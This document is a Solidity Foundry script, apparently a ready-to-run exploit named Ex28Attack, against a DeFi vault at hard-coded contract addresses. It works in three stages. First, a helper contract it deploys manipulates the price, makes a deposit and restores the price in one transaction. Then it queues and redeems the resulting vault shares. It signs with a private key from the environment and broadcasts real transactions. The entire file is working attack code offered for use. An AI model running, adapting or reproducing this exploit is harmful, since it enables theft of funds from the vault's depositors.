// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "./Ex28Executor.sol";

/// Standalone guarded Foundry script for EX-28 (no forge-std).
/// STAGE=1: atomically deploy helper + approve + manipulate/deposit/restore (single attack tx).
/// STAGE=2: queueWithdrawal(shares, sender) -- immediate after STAGE 1 thanks to helper deposit;
///          if sender had a prior direct deposit, wait 600s or use a fresh EOA.
/// STAGE=3: redeemQueuedWithdrawal(ROUND, sender) -- only after the vault operator rebalances
///          and the vault round advances (permissionless trigger does NOT exist).
/// Reads PRIVATE_KEY and stage env vars; RPC_URL supplied via --rpc-url.
interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

contract Ex28Attack {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant VAULT = 0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B;
    address constant WBTC  = 0x0555E30da8f98308EdB960aa94C0Db47230d2B9c;
    address constant USSD  = 0x000000000eCcFf26B795F73fb0A70d48da657fEf;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        uint256 stage = vm.envUint("STAGE");
        IVaultX v = IVaultX(VAULT);
        require(!v.isFlaggedForShutdown(), "flagged for shutdown");
        require(v.getStrategy() != address(0), "no strategy");
        if (stage == 1) _stage1(pk, v);
        else if (stage == 2) _stage2(pk, v);
        else if (stage == 3) _stage3(pk, v);
        else revert("STAGE must be 1, 2 or 3");
    }

    function _stage1(uint256 pk, IVaultX v) internal {
        require(!v.isDepositsPaused(), "deposits paused");
        require(v.checkPriceInDeviation(), "price guard not satisfied");
        address sender = vm.addr(pk);
        uint256 depositUssd = vm.envUint("DEPOSIT_USSD");
        uint256 sellSats = vm.envOr("WBTC_SELL_SATS", uint256(9000));
        uint256 minShares = vm.envOr("MIN_SHARES", uint256(0));
        require(depositUssd > 0 && sellSats > 0, "zero args");
        require(IERC20X(USSD).balanceOf(sender) >= depositUssd, "insufficient USSD");
        require(IERC20X(WBTC).balanceOf(sender) >= sellSats, "insufficient WBTC");
        vm.startBroadcast(pk);
        Ex28Executor ex = new Ex28Executor();
        IERC20X(USSD).approve(address(ex), type(uint256).max);
        IERC20X(WBTC).approve(address(ex), type(uint256).max);
        uint256 shares = ex.attack(depositUssd, sellSats, minShares);
        vm.stopBroadcast();
        emit log_named_address("helper", address(ex));
        emit log_named_uint("shares", shares);
    }

    function _stage2(uint256 pk, IVaultX v) internal {
        address sender = vm.addr(pk);
        uint256 shares = vm.envOr("SHARES", uint256(0));
        if (shares == 0) shares = v.balanceOf(sender);
        require(shares > 0, "no vault shares");
        vm.startBroadcast(pk);
        uint256 round = v.queueWithdrawal(shares, sender);
        vm.stopBroadcast();
        emit log_named_uint("shares_queued", shares);
        emit log_named_uint("round", round);
    }

    function _stage3(uint256 pk, IVaultX v) internal {
        address sender = vm.addr(pk);
        uint256 round = vm.envUint("ROUND");
        require(v.getCurrentRound() > round, "queued withdrawal not executed yet: wait for operator rebalance");
        (uint256 aX, uint256 aY) = v.getRedeemableAmounts(round, sender);
        require(aX > 0 || aY > 0, "nothing redeemable");
        vm.startBroadcast(pk);
        (uint256 outX, uint256 outY) = v.redeemQueuedWithdrawal(round, sender);
        vm.stopBroadcast();
        emit log_named_uint("outX_wbtc_sats", outX);
        emit log_named_uint("outY_ussd_wei", outY);
    }
}
